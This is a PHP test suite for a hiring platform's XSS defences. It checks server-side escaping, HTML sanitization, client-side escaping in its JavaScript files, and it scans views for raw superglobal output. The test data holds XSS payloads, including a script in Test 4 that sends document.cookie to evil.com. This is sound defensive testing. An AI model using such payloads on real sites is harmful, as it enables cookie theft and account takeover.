<?php
/**
 * Test Suite: XSS Sanitization & DOM Injection Defense Verification
 * Verifies server-side HTML escaping (e(), htmlspecialchars()), DOM-based rich text
 * sanitization (sanitizeHtml(), renderRichContent()), and client-side safe DOM sink enforcement.
 */

// Load core helpers and configuration
require_once __DIR__ . '/../../app/Core/helpers.php';
require_once __DIR__ . '/../../app/Core/Helpers/SecurityHelpers.php';
require_once __DIR__ . '/../../app/Core/Helpers/ViewHelpers.php';

$totalTests = 0;
$passedTests = 0;
$failedTests = 0;

function runTest(string $name, callable $test) {
    global $totalTests, $passedTests, $failedTests;
    $totalTests++;
    echo "[TEST {$totalTests}] {$name}... ";
    try {
        $result = $test();
        if ($result === true) {
            echo "PASSED\n";
            $passedTests++;
        } else {
            echo "FAILED (" . ($result ?: 'Assertion failed') . ")\n";
            $failedTests++;
        }
    } catch (\Throwable $e) {
        echo "FAILED (Exception: " . $e->getMessage() . ")\n";
        $failedTests++;
    }
}

echo "====================================================================\n";
echo "   NEXHIRE - XSS & DOM SANITIZATION VERIFICATION SUITE              \n";
echo "====================================================================\n\n";

// TEST 1: Server-Side Base HTML Escaping (e())
runTest("e() helper encodes HTML entities and handles quotes/slashes", function() {
    $payload = '<script>alert("XSS & \'attack\'")</script>';
    $escaped = e($payload);
    
    if (strpos($escaped, '<script>') !== false) {
        return "Unescaped <script> tag remained: {$escaped}";
    }
    if (strpos($escaped, '&lt;script&gt;') === false) {
        return "Tag was not encoded to &lt;script&gt;: {$escaped}";
    }
    if (strpos($escaped, '&quot;') === false && strpos($escaped, '&#034;') === false && strpos($escaped, '&apos;') === false && strpos($escaped, '&#039;') === false) {
        return "Quotes were not entity-encoded: {$escaped}";
    }
    return true;
});

// TEST 2: DOM-based sanitizeHtml() Neutralizes Malicious Payloads
runTest("sanitizeHtml() strips <script>, <iframe>, and event handlers", function() {
    $payloads = [
        '<script>alert(1)</script>' => '',
        '<img src="valid.png" onerror="alert(1)">' => 'onerror attribute not stripped',
        '<iframe src="https://evil.com"></iframe>' => 'iframe tag not stripped',
        '<a href="javascript:alert(1)">Click Me</a>' => 'javascript URI not stripped',
        '<div onmouseover="alert(\'hover\')">Hover me</div>' => 'onmouseover attribute not stripped',
        '<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">Payload</a>' => 'data: URI not stripped'
    ];

    foreach ($payloads as $input => $failureMsg) {
        $sanitized = sanitizeHtml($input);
        if (stripos($sanitized, '<script') !== false) {
            return "Script tag detected in output: {$sanitized}";
        }
        if (stripos($sanitized, 'onerror') !== false) {
            return "onerror event handler remained in output: {$sanitized}";
        }
        if (stripos($sanitized, '<iframe') !== false) {
            return "iframe tag remained in output: {$sanitized}";
        }
        if (stripos($sanitized, 'javascript:') !== false) {
            return "javascript: URI remained in output: {$sanitized}";
        }
        if (stripos($sanitized, 'onmouseover') !== false) {
            return "onmouseover handler remained in output: {$sanitized}";
        }
        if (stripos($sanitized, 'data:text') !== false) {
            return "data URI remained in output: {$sanitized}";
        }
    }
    return true;
});

// TEST 3: sanitizeHtml() Preserves Safe Formatting
runTest("sanitizeHtml() preserves safe tags and standard links", function() {
    $safeHtml = '<p>This is <strong>bold</strong> and <em>italic</em>.</p><ul><li>First item</li><li>Second item</li></ul><p><a href="https://example.com/jobs" target="_blank" rel="noopener">Safe Link</a></p>';
    $sanitized = sanitizeHtml($safeHtml);
    
    if (stripos($sanitized, '<p>') === false || stripos($sanitized, '<strong>bold</strong>') === false) {
        return "Safe paragraph/strong tags corrupted: {$sanitized}";
    }
    if (stripos($sanitized, '<ul>') === false || stripos($sanitized, '<li>First item</li>') === false) {
        return "Safe list tags corrupted: {$sanitized}";
    }
    if (stripos($sanitized, 'href="https://example.com/jobs"') === false) {
        return "Safe external link corrupted: {$sanitized}";
    }
    return true;
});

// TEST 4: renderRichContent() delegates to sanitizeHtml() and neutralizes attacks
runTest("renderRichContent() executes DOM-based sanitization and protects job descriptions", function() {
    $maliciousDesc = '<p>Great opportunity!</p><script>fetch("https://evil.com/steal?c="+document.cookie)</script><img src="x" onerror="alert(document.domain)">';
    $rendered = renderRichContent($maliciousDesc);

    if (stripos($rendered, '<script') !== false) {
        return "renderRichContent() permitted <script> execution";
    }
    if (stripos($rendered, 'onerror') !== false) {
        return "renderRichContent() permitted onerror event handler";
    }
    if (stripos($rendered, 'Great opportunity!') === false) {
        return "renderRichContent() failed to preserve clean text";
    }
    return true;
});

// TEST 5: Client-side app.js Toast and DOM Sinks Verification
runTest("app.js escapes title, message, and embeds DOMPurify", function() {
    $appJs = file_get_contents(__DIR__ . '/../../public/js/app.js');
    if (!$appJs) {
        return "Could not read public/js/app.js";
    }

    if (strpos($appJs, '${escapeHtml(title)}') === false && strpos($appJs, 'escapeHtml(title)') === false) {
        return "showToast does not escape title in app.js";
    }
    if (strpos($appJs, '${escapeHtml(message)}') === false && strpos($appJs, 'escapeHtml(message)') === false) {
        return "showToast does not escape message in app.js";
    }
    if (strpos($appJs, 'window.DOMPurify') === false) {
        return "DOMPurify client-side sanitizer missing from app.js";
    }
    if (strpos($appJs, '${escapeHtml(loadingText)}') === false) {
        return "setButtonLoading does not escape loadingText in app.js";
    }
    return true;
});

// TEST 6: Client-side resume-builder.js Repeater Cards Escaping
runTest("resume-builder.js repeater inputs and parsing report escape user data", function() {
    $builderJs = file_get_contents(__DIR__ . '/../../public/js/resume-builder.js');
    if (!$builderJs) {
        return "Could not read public/js/resume-builder.js";
    }

    // Verify Experience card escaping
    if (strpos($builderJs, '${escapeHTML(exp.company_name') === false) {
        return "renderExperienceList does not escape company_name";
    }
    if (strpos($builderJs, '${escapeHTML(exp.designation') === false) {
        return "renderExperienceList does not escape designation";
    }

    // Verify Education card escaping
    if (strpos($builderJs, '${escapeHTML(edu.degree') === false) {
        return "renderEducationList does not escape degree";
    }
    if (strpos($builderJs, '${escapeHTML(edu.institution') === false) {
        return "renderEducationList does not escape institution";
    }

    // Verify Skills tag escaping
    if (strpos($builderJs, '${escapeHTML(s.skill_name') === false) {
        return "renderSkillsList does not escape skill_name";
    }

    // Verify Projects card escaping
    if (strpos($builderJs, '${escapeHTML(proj.project_name') === false) {
        return "renderProjectsList does not escape project_name";
    }

    // Verify Certifications card escaping
    if (strpos($builderJs, '${escapeHTML(cert.title') === false) {
        return "renderCertificationsList does not escape title";
    }

    // Verify Parse Resume reporting escaping
    if (strpos($builderJs, '${escapeHTML(item)}') === false) {
        return "uploadAndParseResumeFile does not escape item";
    }

    return true;
});

// TEST 7: Raw Unescaped PHP Superglobals Scan in Views
runTest("Views audit: Zero raw unescaped echos of superglobals (<?= \$_GET / \$_POST)", function() {
    $viewsDir = __DIR__ . '/../../app/Views';
    $files = new RecursiveIteratorIterator(new RecursiveDirectoryIterator($viewsDir));
    
    $vulnerablePatterns = [
        '/<\?=\s*\$_GET/i',
        '/<\?=\s*\$_POST/i',
        '/<\?=\s*\$_REQUEST/i',
        '/<\?php\s+echo\s+\$_GET/i',
        '/<\?php\s+echo\s+\$_POST/i',
        '/<\?php\s+echo\s+\$_REQUEST/i',
    ];

    $findings = [];
    foreach ($files as $file) {
        if ($file->isDir() || $file->getExtension() !== 'php') {
            continue;
        }
        $content = file_get_contents($file->getPathname());
        foreach ($vulnerablePatterns as $pattern) {
            if (preg_match($pattern, $content)) {
                $findings[] = $file->getFilename();
                break;
            }
        }
    }

    if (!empty($findings)) {
        return "Found raw unescaped superglobals in: " . implode(', ', array_unique($findings));
    }
    return true;
});

echo "\n--------------------------------------------------------------------\n";
echo "Results: {$passedTests}/{$totalTests} Tests Passed. Failed: {$failedTests}\n";
echo "====================================================================\n";

if ($failedTests > 0) {
    exit(1);
}
exit(0);
